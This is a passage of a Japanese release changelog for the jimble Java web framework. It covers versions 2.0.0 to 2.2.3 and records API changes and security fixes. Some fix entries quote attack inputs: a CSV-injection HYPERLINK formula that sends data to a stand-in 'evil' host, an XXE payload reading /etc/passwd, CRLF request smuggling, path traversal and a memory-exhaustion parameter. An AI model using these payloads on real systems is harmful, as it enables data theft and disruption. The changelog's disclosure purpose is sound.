| **同時に送ると、ログインと二要素認証のロックアウトを素通りできました** | 待ち時間を読んでから失敗を数えていたので、待ち時間が開いた瞬間に N 本同時に送ると、どれも「待たなくてよい」を読んで N 回試せました。`Lockout.attempt` を足し、行に鍵をかけて、読むのと数えるのを1つのトランザクションでするようにしました（試す前に数え、成功したら消します）。記録を読めないときは待たせます |
| **BasicAuth が、認証してもセッション ID を作り直していませんでした**（セッション固定） | 攻撃者が先に植えたセッション ID に、認証済みの印が付きました。作り直すようにしました。何度でも試せたので、`Lockout` で数えるようにしました |
| **バッチ管理画面に CSRF の対策がありませんでした** | 認証が Basic なので、ブラウザが覚えた認証情報は別のサイトからのフォームの POST にも付きます。管理者が罠のページを開くと、バッチを止めたり実行したり、予定を書き換えたりできました。書き換える API は JSON に限りました（別のサイトからは、事前の確認なしに JSON を送れません） |
| **OIDC の3引数の `callback` で、種別つきのルートの二要素認証が素通りになっていました** | 種別を `""` で決め打ちしていたので、`Auth.REALM = "operator"` のルートで operator として登録した人が、コードを聞かれずに入れました |
| **署名つき Cookie の署名を、別の名前の Cookie に移し替えて使えました** | 値だけに署名していたので、攻撃者の決めた値に署名させる場所（入力をフラッシュに入れる、など）が1つでもあると、その署名で別の Cookie を作れました。署名を名前に結びつけました |

### 直したこと（セキュリティ・MCP）

| | |
|---|---|
| **MCP の購読を、ほかのクライアントが上書きしたり取り消したりできました** | 購読を、クライアントが決める要求の識別子（ほとんどは 1, 2, ...）だけをキーにして、プロセス全体で1つの表に持っていました。別のクライアントが同じ識別子で開くと前の購読を黙って上書きし（前のストリームにはもう何も届かない）、`notifications/cancelled` で他人の購読を閉じられました。接続元・`Authorization`・Cookie から作った「相手」と識別子の組で持ち、取り消せるのは開いた相手だけにしました |
| ドキュメント：`/mcp` には認証が無いことと、掛け方を書きました | `Origin` の検査はブラウザしか止めません。`allowed_origins` が空のときの説明が逆になっていたのも直しました（空なら `Origin` の付いた要求を全部断ります）。ツールの `inputSchema` は `required` しか確かめないことも書きました |

### 上げる前に見るところ（DB）

| | |
|---|---|
| **`a.or(b).and(c)` は `(a OR b) AND c` になります** | 2.2.2 までは `a OR (b AND c)` でした（下の「AND と OR の結びつきが、読んだとおりではありませんでした」）。`a OR (b AND c)` にしたいなら `a.or(b.and(c))` か `Dsl.anyOf` で書いてください |
| SQL 結果のキャッシュのキーに、データソースの名前が入ります | 上げた直後は、キャッシュが1度だけ空になります |

### 直したこと（セキュリティ・DB）

| | |
|---|---|
| **SQL 結果のキャッシュが、データソースのあいだで混ざっていました** | キーが SQL とパラメータだけだったので、テナントごとのサブ DB で同じ SQL を流すと**別のテナントの結果が返り**ました。1つの Redis を分け合うアプリや環境のあいだでも混ざりました。キーにデータソースの名前と、新しい設定 `sql_cache.namespace` を入れました |
| **AND と OR の結びつきが、読んだとおりではありませんでした** | `a.or(b).and(c)` を括弧なしの `a OR b AND c` と書いていたので、「公開、または自分のもの」に「自分のテナント」を足したつもりが、ほかのテナントの公開データまで返りました。演算子が入れ替わるところで括弧を付けるようにしました |
| **`apply(Data)` / `setRow(Data)` / `valueRow(Data)` に、許す列を渡す形を足しました** | どの列名でも受け付けるので、リクエストをそのまま渡すと、画面に出していない列を当てられたり（`password_hash|starts_with`）、書き換えてはいけない列を足されたりしました。`apply(data, 列...)` / `setRow(row, 列...)` / `valueRow(row, 列...)` は、ほかの列が来たら `SqlBuildException` です |

### 上げる前に見るところ（util）

| | |
|---|---|
| **`CsvWriter` は、`= + - @` などで始まる値の先頭に `'` を付けます** | 数値（`-5` など）には付けません。CSV をプログラムで読ませていて付けたくなければ `setEscapeFormula(false)` |
| **HTTP クライアントは、https から http へのリダイレクトを追いません**。メモリに読む本文は、解いたあとの大きさで 50MiB までです | 上限は `setMaxResponseSize(バイト)` で変えられます |

### 直したこと（セキュリティ・util）

| | |
|---|---|
| **HTTP クライアントの `setIgnoreSslError(true)` が、JVM 全体のホスト名の確認を止めていました** | システムプロパティを立てていたので、最初に作った HttpClient が無視するものだと、そのあとのすべての HttpClient（OIDC のトークンや JWKS の取得を含む）がホスト名を確かめなくなりました。その1本だけに効くようにしました |
| **HTTP クライアントで、応答の大きさに上限がありませんでした** | 10MB の gzip が何 GB にもなってメモリを使い切りました。解いたあとの大きさで上限を見るようにしました。`deflate` を解くはずのところで、もう一度圧縮していたのも直しました |
| **Bean に移すときに、知らないキーを上限なしに覚え続けていました** | `convertClass` にリクエストを渡すと、キーを変えて送るたびにメモリが増えました（100 万個で 240MB）。覚える数に上限を置きました。static / final / transient の項目には書かないことも明示的に確かめます |
| **`CsvWriter` が、数式として動く値をそのまま書いていました**（CSV インジェクション） | 利用者が名前に `=HYPERLINK("http://evil/?"&A1)` などを入れておくと、管理者が CSV を Excel で開いたときに動きました |

### 上げる前に見るところ（開発とひな形）

| | |
|---|---|
| **`jimbleRun` は `127.0.0.1` で待ち受けます** | 別の端末から開くなら `jimbleRun { host = "0.0.0.0" }`。アプリそのものは、いつも `127.0.0.1` で待ち受けます |
| `jimble new` は `cookie.secure = false` を `conf/application.local.conf` に書きます | 作ったことのあるプロジェクトは、`application.conf` の `cookie { secure = false }` をローカル用のファイルへ移してください |

### 直したこと（セキュリティ・開発とひな形）

| | |
|---|---|
| **`jimble new` が、本番も読む `application.conf` に `cookie.secure = false` を書いていました** | 環境別のファイルは `include "application.conf"` で共通の設定を読むので、本番もそのまま引き継ぎ、セッションや CSRF の Cookie が http でも送られました。ローカル用の `application.local.conf` に分けました。ローカルでない環境で `secure = false` なら、起動時に WARN を出します。ローカルで true のときの案内も、`application.local.conf` に書くよう直しました |
| **`jimbleRun` の開発用プロキシとアプリが、すべての NIC で待ち受けていました** | 同じ LAN やカフェの Wi-Fi の誰でも、開発中のアプリや、ソースの一部を出すビルドエラーの画面を開けました。リクエストのたびに作り直しも走りました。既定でこのマシンからしか開けないようにしました（`host`）。`jimble.server.host` のシステムプロパティで待ち受けるアドレスを決められるようにしました |
| **`jimble new` の `App.java` が、500 のエラーでも例外のメッセージを返していました** | DB の誤り（重複したキーの値など）や内部のパスが、相手にそのまま届きました。500 番台では決まった文言を返すようにしました |

### 上げる前に見るところ

| | |
|---|---|
| **`session.store = "cookie"` のログインは、上げたときに1度切れます** | Cookie セッションの中身に時刻を入れるようにしたので、時刻の無い（2.2.2 までの）Cookie は捨てます。いつ発行されたものか分からず、盗まれた古い Cookie と見分けられないためです |
| **Cookie セッションは、使い続けても発行から 1 日で切れます**（`session.absolute_timeout`） | 長くしたいなら `session.absolute_timeout = 7d` のように書いてください |
| Redis のセッションとキャッシュは、そのまま使えます | 2.2.2 までに書いた値も読めます（下の「Redis に置かれた値から何のクラスでも作っていました」） |

### 直したこと（セキュリティ）

| | |
|---|---|
| **Redis に置かれた値から、何のクラスでも作っていました** | Redisson の既定（`Kryo5Codec`）は、読めるクラスを絞っていません。jimble は文字列しか入れないのに、読むときは何のクラスでも作っていました。**Redis に書き込める相手**（同じネットワーク、SSRF、Redis を共有する別のアプリ）は、セッションを偽造して**ログインをすり抜け**たり、ガジェットを仕込んだりできました。書くのはただの UTF-8 にしました。読むときは、2.2.2 までに Kryo で書いた**文字列だけ**を、登録したクラスしか読まない Kryo で読み替えます（上げた日にセッションが切れず、キャッシュも壊れた値を返しません） |
| **Redis にパスワードを掛けられませんでした** | `redis.username` / `redis.password` を足しました。空なら送りません |
| **Cookie セッション（`session.store = "cookie"`）は、1度盗まれるといつまでも使えました** | 暗号文の中に時刻が無く、`session.timeout` は Cookie の `Max-Age` になるだけでした（守るのはブラウザ）。ログアウトも削除の Set-Cookie を送るだけだったので、**ログアウトしても、タイムアウトを過ぎても使えました**。ドキュメントは「古い値は無効になる」と書いていました。暗号文の中に発行した時刻と最後に使った時刻を入れ、最後に使ってから `session.timeout`、発行から `session.absolute_timeout`（既定 1 日）を過ぎたものを捨てるようにしました。**ログアウトした瞬間に盗まれた写しまで無効にはできません**（サーバーに何も置かないため）。すぐに無効にしたいなら `db` か `redis` にするか、`Auth.revoke` を使ってください |

### AI 向けの skill

| | |
|---|---|
| **`jimble new` / `jimbleSkills` が入れる skill を、2.2.3 に揃えました** | 2.1.0 から直していませんでした。500 番台でも例外のメッセージを返すエラー処理の例と、`cookie.secure = false` を `application.conf` に書く案内を直しました。リクエストを `apply` / `setRow` に渡すときの許す列、1つの値の場所のリスト、`or().and()` の括弧、`view()` の JSON、セキュリティのヘッダ、`trust_proxy` の設定、`Lockout.attempt`、Cookie セッションの期限、OIDC の二要素の種別、プールの既定、Redis のパスワード、`/mcp` の認証を足しました |
| ドキュメントと examples：エラー処理の例を、500 番台では例外のメッセージを返さない形に揃えました | `errors.md` / `auth.md` と、examples の9つのアプリです。skill・ひな形と同じ形にしました |
| ドキュメント：`/mcp` の認証の例を直しました | 別のブロックの `path("/mcp", () -> before(...))` では、フィルタが MCP のルートに付かず、認証が掛かっていませんでした。MCP のクラスの中に `before` を書く形にしました |

---

## 2.2.2（2026-10-01）

**セキュリティの修正版です。早めに上げてください。**特に `ReverseProxy` を使っているアプリは、すぐに上げてください。

### 上げる前に見るところ

| | |
|---|---|
| **1つの値を書く場所にリストや配列を渡すと、`SqlBuildException` になります** | `eq` / `gt` などの比較、`set` / `setRow`、`value` / `valueRow`、関数の引数が対象です。IN で比べるなら `in(...)` を使ってください。`in(...)` の一覧の中の入れ子も断ります（下の「リストを入れるとバインドの位置がずれていました」） |
| **`XmlParser.parse` は DOCTYPE を含む XML を解析しません**（null を返します） | 外部の実体を読ませないためです |
| **`ReverseProxy` は、`.` / `..` を含むパスを 400 で断ります** | パスはセグメントごとにエンコードし直して送ります。`%2F` は `/` として届きます |
| **パラメータ名の添字は 10,000 までです**（`items[10001]` は 400） | 1回のリクエストで伸ばせる配列の合計も、100,000 要素までです |

### 直したこと（セキュリティ）

| | |
|---|---|
| **`ReverseProxy` が、デコードしたパスをそのまま転送先への要求行に書いていました**（2.2.0 から） | `%0d%0a` が改行になり、**転送先への2本目のリクエストを差し込めました**（ヘッダもパスも Host も自由に決められます）。`%2e%2e` が `..` になり、**ベース URL のパスの外へも出られました**（こちらは 2.2.0 より前から）。パスをセグメントごとにエンコードし直し、`.` / `..` を断るようにしました。ソケットに書く直前にも、要求行とヘッダに改行などが無いかを確かめます |
| **値にリストを入れると、バインドの位置がずれていました**（MySQL / MariaDB） | パラメータは入れ子のリストを平らにして渡すので、`?` が1つの場所にリストが来ると値だけが増えます。MariaDB のドライバは**余った値を黙って捨てる**ので、`setRow({"nickname": ["x", 999]})` に `.where(id.eq(me))` を足した UPDATE が **id = 999 の行を書き換えていました**。リクエストの JSON や `a[]=` のフォームは、そのままリストになります。PostgreSQL では例外になっていました |
| **MySQL の `Dsl.jsonExtract` / `jsonUnquote` のパスが、エスケープされずに SQL に入っていました**（SQL インジェクション） | `dateFormat` の書式、`groupConcat` の区切り、テーブルのコメントは `'` を重ねるだけで、MySQL の既定で効くバックスラッシュ（`\'`）で抜けられました。どれもバックスラッシュも重ねるようにしました |
| **`XmlParser.parse` が外部の実体を読んでいました**（XXE） | `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>` で**サーバーのファイルが読め**、`http://` の実体で内側のネットワークへ届きました。DOCTYPE を断り、外部の実体と DTD を読まないようにしました |
| **パラメータ名の大きな添字で、認証の前にメモリを使い切らせられました** | `a[2000000000]=1`（20 バイトほど）で、20 億個の要素を取りにいっていました。`Csrf.verify` の中でも読むので、ログインしていなくても届きました。添字と、伸ばせる要素数の合計に上限を設けました |

### 直したこと

| | |
|---|---|
| `byte[]` の値が1バイトずつに平らにされ、プレースホルダーとずれていました | ビルダーで `set(列, byte[])` などとしたときです。1つの値として渡すようにしました |
| int に収まらない添字（`a[99999999999]`）で 500 になっていました | 400 になります |

---

## 2.2.1（2026-10-01）

### 上げる前に見るところ（DB）

| | |
|---|---|
| **`minimum_idle` を書いていない HikariCP のプールは、常に開けておく本数が 10 から 1 になります** | ドキュメントの既定（最小 1）が効いていなかったのを直したためです（下の「プールの大きさの既定」）。起動直後から 10 本開けておきたいなら `minimum_idle = 10` と書いてください |
| **`maximum_pool_size` に 0 以下を書くと起動時に止まります** | これまでは黙って無視していました（HikariCP は 10 で動き、Agroal は落ちていました）。`minimum_idle` に負の数を書いた場合も止まります |

### 直したこと（DB）

| | |
|---|---|
| **Agroal で DB が再起動すると、DB が戻ってからも約 20 秒、すべての問い合わせが失敗していました** | jimble が Agroal に「どの例外で接続を捨てるか」を渡していなかったためです。Agroal の既定は「どの例外でも捨てない」なので、**切れた接続をプールに戻しては渡し続け**、裏の定期確認（`keepalive_time`、既定 30 秒）が回るまで直りませんでした（手元で約 12 万件の失敗）。`product` に合わせて Agroal 同梱の見分け方（`MySQLExceptionSorter` / `PostgreSQLExceptionSorter`）を渡すようにしました。DB が戻ってから約 1 秒で立ち直ります。ふだんの速さは変わりません |
| **Agroal で `maximum_pool_size` を書かないと、起動時に落ちていました** | 「max size attribute is mandatory」。プールの大きさを書かないと 0 のままで、プールに渡していなかったためです |
| **プールの大きさの既定（上限 10・最小 1）が効いていませんでした** | 上と同じ原因で、HikariCP は自分の既定（上限 10・**最小も 10**）で動いていました。書かなければ、どちらのプールも上限 10・最小 1 になるようにしました |
| ドキュメント：`validate_on_borrow` の説明を足しました | 取り出すたびに確かめるので、**速さが半分ほどになります**。DB の再起動に備えるだけなら要りません（上の直しで、切れた接続は例外を見て捨てます） |

---

## 2.2.0（2026-10-01）

**`ReverseProxy` で nginx の `proxy_set_header`・`proxy_redirect` などと同じことをできるようにした版**。あわせて `jimble.io.buffer_size` の使い方を見直し、既定を 256KiB から 64KiB にしました。

### 上げる前に見るところ（ReverseProxy）

| | |
|---|---|
| **`Location` / `Refresh` を書き換えるようになります** | 転送先の URL で始まるもの（`http://backend:8080/moved`）を、ブラウザから見えるパス（`/api/moved`）にします（nginx の `proxy_redirect default`）。相対の値（`/moved`）はそのままです。これまでどおりにするなら `noRedirectRewrite()` |
| **転送先との接続は1回ごとに切ります** | JDK の `HttpClient`（接続を使い回し、HTTP/2 も話す）をやめ、HTTP/1.1 をソケットで直に話します（nginx の既定と同じ）。`Host` を決められるようにするためです |
| **`X-Forwarded-Port` を足します** | |

### 足したこと（ReverseProxy：nginx の proxy_set_header ほか）

| | |
|---|---|
| **`preserveHost()`** | 元の `Host` をそのまま渡します（`proxy_set_header Host $http_host`）。転送先が Host で振り分けるときに使います。これまでは JDK の `HttpClient` の制約で、`Host` を決められませんでした |
| **`setHeader(名前, 値)` / `setHeader(名前, context -> 値)` / `removeHeader(名前)`** | リクエストヘッダを足す・上書きする・送らない（`proxy_set_header`）。`Host` も決められます |
| **`hideResponseHeader(名前)`** | 転送先の応答ヘッダを返さない（`proxy_hide_header`） |
| **`redirect(元, 先)` / `noRedirectRewrite()`** | `Location` / `Refresh` の書き換え（`proxy_redirect`） |
| **`cookieDomain(元, 先)` / `cookiePath(元, 先)`** | `Set-Cookie` の `Domain` / `Path` の書き換え（`proxy_cookie_domain` / `proxy_cookie_path`） |
| **`ReverseProxy.mount(パス, 設定したプロキシ)`** | 設定したプロキシを組み込みます |
| **`Response#addResponseHeader(名前, 値)`** | 同じ名前があっても上書きせずに足します（`Set-Cookie` のように何行も送るヘッダ） |

### 直したこと（ReverseProxy）

| | |
|---|---|
| **転送先が gzip で返すと、ブラウザが本文を読めませんでした** | `Content-Encoding` を落としたうえで、jimble がもう一度 gzip をかけていました（1回解いても gzip のまま）。`Content-Encoding` をそのまま渡すようにしました（付いていれば jimble は圧縮し直しません） |
| **転送先の `Set-Cookie` が2つ以上あると、最後の1つしか届きませんでした** | 上書きしていたためです。全部届くようにしました |
| **2行の `Cookie` などを `", "` で繋いだ1行にして送っていました** | 来た行のまま送るようにしました |

### 変わったこと（レスポンス）

| | |
|---|---|
| **`jimble.io.buffer_size` の既定を 256KiB から 64KiB にしました** | 測って決め直しました（下の2つを入れたうえで）。ファイルの送信は 256KiB でも 64KiB でも速さが同じで、1回に使うメモリは 256KiB が約 700KB、64KiB が約 150KB でした。**256KiB と書いてあるアプリは、そのまま 256KiB で動きます** |
| **JSON / JSONL を返すとき、小さな JSON で大きなメモリを取らなくなりました** | これまでは返すたびに `io.buffer_size` の大きさの配列を取っていたので、**100 バイトの JSON でも1回に約 350KB** 使っていました。8KiB で始め、足りなければ倍にしていき、`io.buffer_size` まで伸ばすようにしました。小さな JSON では1回あたり約 22KB になります。大きな JSON の速さは変わりません |
| **ファイル・ストリームを送るとき、読む側に `BufferedInputStream` を挟まなくなりました** | 同じ大きさの配列をもう1つ取り、中身を1度余計に写すだけでした。**写す配列そのもの（これまで 16KiB 固定）を `io.buffer_size` の大きさ**にしました。`ioBufferSize(n)` で決めた大きさも効きます。手元の計測で、ファイルの送信が約 1 割速くなりました |
| `ResponseSink` に `send(InputStream, long, int)` を足しました | 写すときの配列の大きさを受け取ります。既定の実装は `send(InputStream, long)` に任せるので、`ResponseSink` を自分で実装しているコードは直さなくて構いません |

---

## 2.1.5（2026-10-01）

### 直したこと（CSV）

| | |
|---|---|
| **2.1.4 で、アプリの `new CsvReader(file, 1, 2)` がコンパイルできなくなっていました** | 「`CsvReader` にアクセスできません／`de.siegmar.fastcsv.reader.CsvReader` のクラス・ファイルが見つかりません」。2.1.4 で足した**非公開のコンストラクタの引数に FastCSV の型**が出ていたためです。javac は呼び出し先を決めるとき、引数の数が合うコンストラクタを `private` も含めて全部比べ、その引数の型のクラスを読みにいきます。FastCSV は jimble-util の `implementation` の依存で、**アプリのコンパイル時のクラスパスには無い**ので、そこで落ちていました。引数を jimble 側の非公開の型で包みました。ほかの公開しない依存（Tika・JTS・Caffeine・jBCrypt・Brotli・Helidon・cron-utils）について、公開クラスのシグネチャに出ていないことも確かめました |

---

## 2.1.4（2026-10-01）

**起動直後に Web のリクエストや MQ の処理が止まることがあったのを直した版**（codegen の生成物）。あわせて CSV の BOM の扱いを直しました。

### 上げる前に見るところ

| | |
|---|---|
| **codegen を流し直してください** | 生成物の形が変わりました（下の「起動直後に止まる」）。**ライブラリを上げるだけでは直りません**——壊れているのは生成物のほうです。`codegen` を流すと、`db/<データソース>/<スキーマ>Schema.java` が増え、テーブルクラスの `import` と `instance()` が変わります。アプリから見える書き方（`BlogExample.post` / `BlogExample.db()` / `Post.instance()`）は変わりません |

### 直したこと（codegen）

| | |
|---|---|
| **起動直後に、Web のリクエストや MQ の処理が止まったまま返らないことがありました（2回に1回ほど）** | 生成物のクラスの初期化が**互いを待って止まっていました**（クラス初期化のデッドロック）。スキーマクラス（`Aqsell`）は初期化の中で全テーブルクラスを初期化し、テーブルクラスは列を作るときにスキーマクラスを `new` していたので、**2つのクラスが互いの初期化を必要とする輪**になっていました。1つのスレッドなら通りますが（D-174）、Web のリクエストが `Shop` を、MQ が `JobHistory` を**同時に初めて**触ると、どちらも永久に止まります。一度でも全部の初期化が済めば起きないので、「起動直後だけ・2回に1回」になっていました（aqSell の jimbleRun で、nginx が 504 を返して見つかりました）。スキーマを**テーブルの定数を持たない実体（`AqsellSchema`）**と、それを継承して定数を持つスキーマクラス（`Aqsell`）に分け、テーブルクラスは実体を `new` するようにしました。スキーマから取るテーブルの一覧（`tableList()`）は変わりません |

### 直したこと（CSV）

| | |
|---|---|
| **`CsvReader` の BOM を FastCSV に落とさせるようにしました** | 文字コードが UTF 系なら、FastCSV の `detectBomHeader` を立てて読みます（自前の BOM の取り除きはやめました）。**BOM があれば、その BOM が示す文字コードで読みます**——UTF-8 と指定したのに中身が UTF-16LE の BOM 付きなら、これまでは文字化けしていましたが、いまは UTF-16LE で読みます。`Reader` を渡したときは FastCSV の BOM の検出が効かないので、先頭の BOM を1文字だけ落とします（これまでどおり） |
| **`CsvWriter` を1行も書かずに閉じると、ファイルが開いたままでした** | 閉じるようにしました |

### 足したこと（CSV）

| | |
|---|---|
| **`CsvWriter#setWithBom(boolean)`** | 書き始めに BOM を付けます（Excel に UTF-8 の CSV を開かせるとき）。**文字コードが UTF 系のときだけ効きます**（Shift_JIS などでは何もしません）。`UTF-16`（向きの指定なし）は Java が自分で BOM を書くので、二重には付けません。1行も書かずに閉じても BOM だけは書きます |

---

## 2.1.3（2026-09-30）

**DB の一瞬の失敗で、スケジューラが止まったり心拍が途切れたりしていたのを直し、DB の接続を借りるスレッドを減らした版。**接続プールの設定を2つ足しましたが、どちらも書かなければこれまでどおりです。

### 上げる前に見るところ

| | |
|---|---|
| **`connection_pool_type = "agroal"` で Agroal を作れないと、起動が止まります** | これまでは黙って HikariCP で動いていました。設定の食い違い（`minimum_idle` が `maximum_pool_size` より大きい など）を直してください |
| **Agroal の `connection_test_query` が生存確認に使われます** | これまでは接続直後に1度流すだけで、しかも `connection_init_sql` を押しのけていました。両方書いていたなら、`connection_init_sql` が流れるようになります |

### 直したこと

| | |
|---|---|
| **DB を一瞬読めなかっただけで、スケジューラが止まっていました** | `SchedulerControl.isEnabled()` が、読めないと「止める」を返していたためです。動いているスケジューラはこれで止める印を見ているので、**自分から降りて二度と戻りませんでした**。読めなければ前に読めた値のまま続けます。一度も読めていなければ、これまでどおり動かしません |
| **バッチの心拍が、DB の失敗1回で途切れていました** | 心拍のスレッドが例外で終わり、二度と `updated_at` を打ちませんでした。途切れると alive を過ぎて同時実行数から外れ（**同じバッチがもう1本起動できる**）、その3倍で実行情報が掃除されます。失敗はログに出して、次の間隔で打ち直します |
| **トランザクションを始められなかったとき、接続がプールへ戻らないことがありました** | `setAutoCommit(false)` が失敗すると、取った接続を握ったまま抜けていました。`DBUtil.getMainDB().transaction(...)` のように DB を使い捨てにする書き方で漏れます。その場で返します |
| **Agroal の `keepalive_time` に `idle_timeout` の値が入っていました** | `idleValidationTimeout` に `idle_timeout`（既定 10 分）を渡していました。`keepalive_time` を、裏の定期確認と「それより長く寝ていた接続を渡す前の確認」に渡します |
| **同時に起動したバッチが、最初だけ 5 秒ほど待たされていました（macOS）** | 既定の `batch.scheduler_id` に使うホスト名を `InetAddress.getLocalHost()` で取っていたためです。あれはホスト名を名前解決するので、ホスト名が `/etc/hosts` に無い macOS では mDNS の時間切れまで止まります。プロセスで最初の `BatchExecutor.parseArgs` がこれを踏み、同時に起動したバッチは全員そこで待っていました。名前解決をしない取り方（Linux は `/proc/sys/kernel/hostname`、ほかは `hostname` コマンド）を先に使います。どれも OS のホスト名そのものなので、**scheduler_id の値は変わりません**（これまで名前解決に失敗して `unknown` になっていた環境だけは、ホスト名になります） |

### DB の接続を借りるスレッドを減らした

スケジューラのプロセスは、何もしていないときでも**7本前後のスレッドがそれぞれ定期的に DB の接続を借りていました**（MQ のワーカーが1本ずつ・止める印の確認・定期処理・バッチごとの心拍）。ふだんは 1ms で返るので重なりませんが、DB の応答が数秒遅れると**全員が同時に1本ずつ握り**、プールが埋まって取得待ちが時間切れになっていました。

| | |
|---|---|
| **MQ：DB から取るのはキューごとに1本の取り出し役だけ** | ワーカーは待っている間 DB を触らず、取り出し役から渡されるのを待ちます。取り出し役は手の空いたワーカーがいるときだけ取り、その場で渡します（先読みはしません。止めても `running` の行を取り残しません）。`mq.thread_count.<種別>` は並んで処理する数のままで、増やしても待っているときの接続は増えません |
| **スケジューラ：止める印の確認を定期処理のスレッドに載せました** | 本体のスレッドは DB を触らずに待つだけです。何もしていないスケジューラで DB を借りるのは、定期処理（`jimble-scheduler`）とキューの取り出し役の2本だけになります |
| **バッチの心拍：プロセスで1本にまとめました** | 実行中のバッチ全部を、1本のスレッドが1本の `UPDATE ... WHERE uid IN (...)` で打ちます。バッチがいなくなればスレッドは終わります |

### 足したこと

| | |
|---|---|
| **`db.<名前>.leak_timeout`** | これより長く握られた接続を、リークの疑いとして警告します（HikariCP / Agroal。既定 `0s` = 見ない） |
| **`db.<名前>.validate_on_borrow`** | 取り出すたびに生存確認します（Agroal だけ。既定 `false`。HikariCP はいつも確かめます） |

---

## 2.1.2（2026-09-30）

### 直したこと（jimbleRun）

| | |
|---|---|
| **開発用のプロキシが `Host` を引き継いでいませんでした** | 転送に JDK の `HttpClient` を使っていたので、`Host`（制限ヘッダ）が接続先の `127.0.0.1:9100` に付け直され、**アプリにはブラウザが叩いたホストが届いていませんでした**（ホストで振り分けるアプリ・絶対 URL を組むアプリが、開発のときだけ食い違う）。転送を HTTP/1.1 のソケットで直に書き、`Host` をそのまま渡すようにしました。制限を外すシステムプロパティ（`jdk.httpclient.allowRestrictedHeaders`）を使わなかったのは、`jimbleRun` が Gradle と同じ JVM で動くため、先に読まれていれば効かず、Gradle 全体にも効いてしまうからです |
| **アプリが止まっているときの「アプリに繋がりません」（502）の画面が、1度も出ていませんでした** | 画面を送る前に接続を閉じていたので、ブラウザには空の応答だけが返っていました。502 / 500 / 503 の画面が届くように直しました |

---

## 2.1.1（2026-09-30）

### 直したこと

| | |
|---|---|
| **`jimble.io.buffer_size` をドキュメントどおり `256KiB` と書くと、ファイルを送るたびに 500 になっていました** | 設定の説明は単位つきで書く例なのに、コードは整数で読んでいました。**単位つきで読むように直しました**（`256KiB` / `1MiB` など）。これまで動いていた**素の数値（`262144` など）もバイトとして受けます**。そのときは単位を書くよう1度だけ警告します。0 以下や 2GiB 以上は、直し方つきの `IllegalStateException` です |
| **OIDC の `clock_skew` / `discovery_ttl` を単位つきで書くようにしました**（D-159） | 時間の設定は単位を書く決まりなのに、この2つだけ素の数値（秒）で読んでいました。`clock_skew = 60s` / `discovery_ttl = 1h` のように書きます。**これまでの素の数値も秒として受けます**（単位を書くよう1度だけ警告します）。既定値（60 秒 / 1 時間）と下限は変わりません |

---

## 2.1.0（2026-09-29）

**利用者を外からログアウトさせられるようにした版**（F-W-33 / D-199）。足すだけで、既存の API と振る舞いは変えていません。

### 上げる前に見るところ

| | |
|---|---|
| **パスワード変更で `Remember.forgetAll` を呼んでいるなら、`Auth.revokeOthers(context)` に替えてください** | `forgetAll` が消すのは remember-me の記憶だけで、**ほかの端末でいまログインしているセッションはそのまま入れました**。これまでのドキュメントとサンプルは「全端末からログアウトも `forgetAll`」と書いていましたが、誤りでした。`./gradlew jimbleCheck` が J402 で該当する行を出します |
| **表 `auth_revocation` が増えます** | 初めて要ったとき（ログインしている人の最初のリクエスト）に作ります。**行ができるのは締め出したことのある人だけ**です。codegen からは外れます |
| **`Auth.PUBLIC`（`NO_SESSION` なし）のルートでも、`Auth.guard` がセッションを読みます** | 締め出された人を公開のルートでもログイン中に見せないためです。セッションの Cookie が無いリクエストは何も増えません |
| **依存を上げました** | logback 1.6.4 / slf4j 2.0.20（どちらもパッチ） |

### 足したこと（F-W-33）

| | |
|---|---|
| **`Auth.revoke(userId)` / `Auth.revoke(realm, userId)`** | その人のログインを、ほかの端末も含めて全部終わらせます。管理画面・バッチ・MQ から呼べます（`WebContext` は要りません）。**remember-me の記憶も一緒に消します** |
| **`Auth.revokeOthers(context)`** | いまの端末だけ残して、ほかを終わらせます（パスワードを変えたあとに呼ぶ） |
| **Cookie セッションでも効きます** | セッションを探して消すのではなく、利用者ごとの世代番号を上げ、それより古い番号でログインしたセッションを `Auth.guard` が弾きます |
| **上げた日に誰もログアウトされません** | 上げる前のセッションと、締め出したことの無い人は世代 0 です |
| **設定 `auth.revocation.*`** | `enabled`（既定 `true`）、`cache_ttl`（既定 `5s`。**複数台では、ほかの台で効くまで最大この時間遅れる**。呼んだ台では即座に効く） |
| **失敗は例外** | `revoke` は書けなければ（DB が無い・`enabled = false` も）`IllegalStateException`。`guard` は世代を引けなければ通さずに例外 |
| **jimbleCheck J402** | `Remember.forgetAll(...)` があって、同じファイルに `Auth.revoke` / `revokeOthers` が無ければ WARN |

**やらないこと**：張りっぱなしの WebSocket は切りません（接続の一覧はアプリが持っています）。これからのログインは止めません（盗まれたアカウントは、先にパスワードを変えるか止めてから `revoke`）。

### 直したこと（jimbleCheck）

| | |
|---|---|
| **`long id = db.insertKey(SQL.insert(...))` を J810 で出していました** | 呼び出し元を読む正規表現が引数の中まで入り、`SQL.insert(` を戻り値の無くなった `db.insert(` と取り違えていました。呼び出し元は識別子と空の `()` だけを `.` でつないだものとして読みます。同じ読み方をしていた J803 / J901 / J902 も直しました（`cache.get(SQL.select(...))` などを出さない） |

### 直したこと（DB）

| | |
|---|---|
| **MySQL で `Dsl.year(...)` を `getInt` すると `DataConversionException` になっていました** | `YEAR(x)` は結果の列の型が `YEAR` になり、Connector/J が既定で `java.sql.Date`（`2026-01-01`）として返します。1.x は読めない値が黙って 0 になっていたので見えず、2.0.0 で D-195 により例外として表に出ました。MySQL でも `EXTRACT(YEAR FROM x)` を出し、PostgreSQL と同じく数で返します |

---

## 2.0.0（2026-09-28）

**間違えやすい API を消し、型を変えた版（段D）。**戻り値を捨てると効かない・黙って何もしない書き方を作り直しました（D-193〜D-198）。
**壊れ方はコンパイルエラーか例外だけです。**黙って意味が変わる変更はしていません。
上げ方は [2.0 への移行](https://jimble.io/ja/migrate-2) にまとめました。1.5 で `./gradlew jimbleCheck --target=2.0` を流してから上げるのが近道です。

### 上げる前に見るところ

| | |
|---|---|
| **DB の失敗はすべて例外になりました**（D-193） | `null` / `-1` / `false` を返して `isError()` で見る書き方は無くなりました。失敗は `SqlExecuteException`（非検査）、一意制約の違反は子の `DuplicateKeyException` です |
| **`select` は `Optional<Data>` です**（D-193） | `Data row = db.select(...)` はコンパイルエラーになります。1.x と同じ「無ければ null」は `.orElse(null)` |
| **トランザクションの中で SQL の失敗を受け止めると、確定できません**（D-193） | catch して続けても `tx.commit()` が `DB_004` で断り、全部巻き戻します。一意制約を「あれば更新」に使っていたなら、トランザクションの外で受けるか `ON CONFLICT` へ |
